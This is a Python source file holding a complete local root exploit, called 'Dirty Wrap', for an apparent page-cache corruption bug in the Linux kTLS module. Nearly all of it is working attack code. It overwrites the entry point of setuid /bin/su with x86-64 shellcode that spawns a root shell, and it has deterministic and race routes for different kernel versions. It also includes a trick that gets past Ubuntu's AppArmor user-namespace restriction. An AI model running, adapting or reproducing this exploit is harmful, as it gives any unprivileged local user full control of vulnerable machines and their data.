#!/usr/bin/env python3
"""
SPDX-License-Identifier: MIT
Copyright (c) 2026 Juan Agustin Niccolini <juanagusnicco@gmail.com>

Dirty Wrap - a page cache corruption bug in the Linux tls module.

Astra/ET_EXEC patched version:
  * e_entry is translated to a file offset through the PT_LOAD program
    headers instead of assuming a PIE layout (vaddr == file offset).
    Works for both ET_DYN (PIE) and ET_EXEC (non-PIE, e.g. Astra Linux) su.
  * ELF64 validation + short-read guards.

Hardening pass (2026-12):
  * page size comes from the kernel via os.getpagesize() instead of a
    hardcoded 4096 - correct on 64K-base-page arm64/ppc64 kernels
  * e_machine (EM_X86_64) and host arch (uname) are validated so the
    x86-64 shellcode cannot be silently written into a foreign-arch ELF
  * warns if the target lacks the setuid bit (the page-cache overwrite
    still works, but exec()ing a non-setuid file yields no root shell)
  * DIRTYWRAP_TARGET env var retargets the exploit without editing
  * ELF parsing factored into resolve_entry_offset() (importable/testable)

It overwrites the page-cache pages of a root-owned setuid binary (/bin/su) with
attacker chosen bytes by abusing sk_msg_clone()'s copy-cursor handling on the
software-kTLS send path. The write never marks the page dirty, so it is not
expected to reach disk; The exploit does no damage by itself but any program
that runs `su` next becomes root. Running `echo 3 > /proc/sys/vm/drop_caches`
(or ordinary eviction) restores the original file exactly.

Two routes reach the same primitive:
  * deterministic - kernels >= 6.5 (those with splice_to_socket); tried first
  * race          - older kernels; a helper thread interleaves sends with the
                    splice to land the same scatterlist coalescing

Run as an unprivileged user. On success it exec()s /bin/su, which now begins
with our shellcode and opens a root shell. For authorized testing only.
"""
import os
import stat
import sys
import socket
import ctypes
import threading

# --- Linux socket option / flag constants -----------------------------------
SOL_TCP       = 6          # IPPROTO_TCP
TCP_ULP       = 31         # attach a kernel upper-layer protocol
SOL_TLS       = 282        # setsockopt level for kTLS (linux/tls.h)
TLS_TX        = 1          # install the transmit-side crypto_info
MSG_MORE      = 0x8000     # "more data coming": hold the TLS record open
MSG_DONTWAIT  = 0x40       # non-blocking recv
SPLICE_F_MORE = 4           # splice "more data coming": also holds the record

EM_X86_64 = 62             # e_machine value for x86-64 ELF images

# Base page size of *this* kernel - the overwrite loop must never straddle a
# page-cache page, and not every kernel uses 4K base pages (arm64/ppc64: 64K).
# os.getpagesize() is missing on some Python builds; fall back to sysconf.
try:
    PAGE = os.getpagesize()
except AttributeError:
    try:
        PAGE = os.sysconf("SC_PAGE_SIZE")
    except (AttributeError, ValueError, OSError):
        sys.exit("[!] cannot determine the kernel page size (getpagesize/"
                 "sysconf unavailable) - refusing to guess")

TLS_CRYPTO_INFO = b"\x03\x03\x33" + bytes(37)

# 34-byte x86-64 shellcode written over the ELF entry point: setuid(0) then
# execve("/bin/sh"). The next run of /bin/su (setuid root) runs it as root.
PAYLOAD = bytes.fromhex(
    "31ff"                  # xor edi, edi
    "6a69" "58"             # push 0x69 ; pop rax   (__NR_setuid)
    "0f05"                  # syscall               -> setuid(0)
    "31d2"                  # xor edx, edx
    "52"                    # push rdx              (string terminator)
    "48b82f62696e2f736800"  # movabs rax, "/bin/sh\0"
    "50"                    # push rax
    "4889e7"                # mov rdi, rsp          (rdi = "/bin/sh")
    "52"                    # push rdx              (argv NULL)
    "57"                    # push rdi              (argv[0])
    "4889e6"                # mov rsi, rsp          (rsi = argv)
    "6a3b" "58"             # push 0x3b ; pop rax   (__NR_execve)
    "0f05"                  # syscall               -> execve("/bin/sh", argv, NULL)
)

TARGET = os.environ.get("DIRTYWRAP_TARGET", "/bin/su")

# Switch the GIL often so the race-route helper thread can interleave tightly.
sys.setswitchinterval(1e-6)

# splice()/vmsplice() are not exposed by the os module; call them through libc.
libc = ctypes.CDLL(None)
splice = libc.splice
vmsplice = libc.vmsplice


def resolve_entry_offset(path, payload_len):
    """Open `path`, validate it as a little-endian ELF64 x86-64 image, and
    translate e_entry into a file offset through the PT_LOAD program headers
    (correct for both ET_DYN/PIE and ET_EXEC/non-PIE layouts).
    Returns (fd, entry_off, fsize)."""
    fd = os.open(path, os.O_RDONLY)
    st = os.fstat(fd)
    fsize = st.st_size

    hdr = os.pread(fd, 64, 0)
    if len(hdr) < 64 or hdr[:4] != b"\x7fELF":
        sys.exit(f"[!] {path} is not an ELF file (first bytes: {hdr[:32]!r}). "
                 f"Point DIRTYWRAP_TARGET at a setuid-root ELF64 binary.")
    if hdr[4] != 2:  # ELFCLASS64
        sys.exit(f"[!] {path} is not a 64-bit ELF (EI_CLASS={hdr[4]}); "
                 f"the embedded shellcode is x86-64 only.")
    if hdr[5] != 1:  # ELFDATA2LSB
        sys.exit(f"[!] {path} is not little-endian (EI_DATA={hdr[5]}).")
    e_machine = int.from_bytes(hdr[18:20], "little")
    if e_machine != EM_X86_64:
        sys.exit(f"[!] {path}: e_machine={e_machine}, expected EM_X86_64 "
                 f"({EM_X86_64}); the embedded shellcode is x86-64 only.")
    host_machine = os.uname().machine
    if host_machine not in ("x86_64", "amd64"):
        sys.exit(f"[!] host arch is {host_machine}, but the embedded "
                 f"shellcode is x86-64 only.")
    if not (st.st_mode & stat.S_ISUID):
        print(f"[-] warning: {path} has no setuid bit - the page-cache "
              f"overwrite will work, but exec()ing it will not give root")

    e_entry     = int.from_bytes(hdr[24:32], "little")
    e_phoff     = int.from_bytes(hdr[32:40], "little")
    e_shoff     = int.from_bytes(hdr[40:48], "little")
    e_phentsize = int.from_bytes(hdr[54:56], "little")
    e_phnum     = int.from_bytes(hdr[56:58], "little")
    e_shentsize = int.from_bytes(hdr[58:60], "little")

    # Extended numbering: real phnum lives in sh_info of section header 0.
    if e_phnum == 0xFFFF:
        if not e_shoff or not e_shentsize:
            sys.exit(f"[!] {path}: PN_XNUM set but no section header table")
        sh0 = os.pread(fd, e_shentsize, e_shoff)
        if len(sh0) < 64:
            sys.exit(f"[!] {path}: short read on section header 0 (PN_XNUM)")
        e_phnum = int.from_bytes(sh0[44:48], "little")

    entry_off = None
    for i in range(e_phnum):
        ph = os.pread(fd, e_phentsize, e_phoff + i * e_phentsize)
        if len(ph) < 56:
            break
        p_type   = int.from_bytes(ph[0:4],  "little")
        p_offset = int.from_bytes(ph[8:16], "little")
        p_vaddr  = int.from_bytes(ph[16:24], "little")
        p_filesz = int.from_bytes(ph[32:40], "little")
        if p_type == 1 and p_vaddr <= e_entry < p_vaddr + p_filesz:  # PT_LOAD
            entry_off = e_entry - p_vaddr + p_offset
            break

    if entry_off is None:
        sys.exit(f"[!] e_entry={hex(e_entry)} is not covered by any PT_LOAD segment")
    if entry_off + payload_len > fsize:
        sys.exit(f"[!] payload at file offset {hex(entry_off)} overruns file "
                 f"(size {fsize})")
    print(f"[+] {path}: ELF64/x86-64, size={fsize}, e_entry={hex(e_entry)}, "
          f"entry file offset={hex(entry_off)}, page size={PAGE}")
    return fd, entry_off, fsize


if __name__ == "__main__":
    target, entry_off, fsize = resolve_entry_offset(TARGET, len(PAYLOAD))

    # --- kTLS socket: loopback self-connect, then attach the TLS ULP ---------
    sock = socket.socket()
    sock.bind(("", 0))
    sock.connect(sock.getsockname())
    sock_fd = sock.fileno()

    # Make tls.ko available even when it is not already loaded: create a bond
    # interface inside a fresh user+net namespace (this autoloads bonding,
    # which depends on - and so pulls in - tls). aa-exec runs it under the
    # "rpm" AppArmor profile to sidestep Ubuntu's unprivileged-userns
    # restriction; the "|| ..." falls back to a plain unshare elsewhere.
    unshare_bond = "unshare -Urn ip l a x type bond 2>/dev/null"
    os.system("aa-exec -p rpm " + unshare_bond + " || " + unshare_bond)

    sock.setsockopt(SOL_TCP, TCP_ULP, b"tls")
    sock.setsockopt(SOL_TLS, TLS_TX, TLS_CRYPTO_INFO)

    # --- plumbing -----------------------------------------------------------
    pipe_r, pipe_w = os.pipe()
    sp_a, sp_b = socket.socketpair()      # source of the "adjacent" TCP bytes
    sp_b_fd = sp_b.fileno()

    # One-byte iovec for the race route's vmsplice (iovec{base = buf, len = 1}).
    gadget_buf = ctypes.create_string_buffer(4096)
    gadget_iov = (ctypes.c_void_p * 2)(ctypes.addressof(gadget_buf), 1)

    # Shared state between the main thread and the race-route helper.
    step = [0]
    payload_box = [b"\x90"]

    def race_sender():
        """Race route helper: send on `sock` when the main thread cues it."""
        while True:
            if step[0] == 1:
                sock.send(payload_box[0][:1], MSG_MORE)
                step[0] = 2
            elif step[0] == 3:
                sock.send(payload_box[0], MSG_MORE)
                step[0] = 4

    threading.Thread(target=race_sender, daemon=True).start()

    def first_wrong_byte():
        """Index of the first payload byte not yet written, -1 once fully
        written, -2 if the read came back short."""
        cur = os.pread(target, len(PAYLOAD), entry_off)
        if len(cur) < len(PAYLOAD):
            return -2
        return next((i for i in range(len(PAYLOAD)) if cur[i] != PAYLOAD[i]), -1)

    # --- main overwrite loop --------------------------------------------------
    deterministic = True
    pos = first_wrong_byte()
    if pos == -2:
        sys.exit("[!] short read at the payload offset - target layout unexpected")
    while pos >= 0:
        # Do at most one page's worth, and never straddle a page boundary.
        n = min(len(PAYLOAD) - pos, PAGE - (entry_off + pos) % PAGE)

        if deterministic:
            os.lseek(target, entry_off + pos, 0)
            splice(target, 0, pipe_w, 0, n, 0)
            splice(pipe_r, 0, sock_fd, 0, n, SPLICE_F_MORE)
            sp_a.send(16 * b"C")
            splice(sp_b_fd, 0, pipe_w, 0, 16, 0)
            splice(pipe_r, 0, sock_fd, 0, 16, SPLICE_F_MORE)
            sock.send(PAYLOAD[pos:pos + n], MSG_MORE)
        else:
            n = min(n, 15)
            filler = 16 - n
            payload_box[0] = b"\x90" + PAYLOAD[pos:pos + n]
            step[0] = 1
            while step[0] != 2:
                pass
            sp_a.send(filler * b"C")
            os.lseek(target, entry_off + pos, 0)
            splice(target, 0, pipe_w, 0, n, 0)
            splice(sp_b_fd, 0, pipe_w, 0, filler, 0)
            vmsplice(pipe_w, gadget_iov, 1, 0)
            step[0] = 3
            splice(pipe_r, 0, sock_fd, 0, n + filler + 1, 0)
            while step[0] != 4:
                pass
            step[0] = 0

        # Flush the record, then drain anything readable without blocking.
        sock.send(b"Z")
        try:
            sock.recv(1 << 20, MSG_DONTWAIT)
        except OSError:
            pass

        nxt = first_wrong_byte()
        if nxt == -2:
            sys.exit("[!] short read mid-loop - aborting")
        if deterministic and nxt == pos:
            deterministic = False
        pos = nxt

    # /bin/su's page cache now begins with our shellcode; exec it to get root.
    os.execl(TARGET, TARGET)
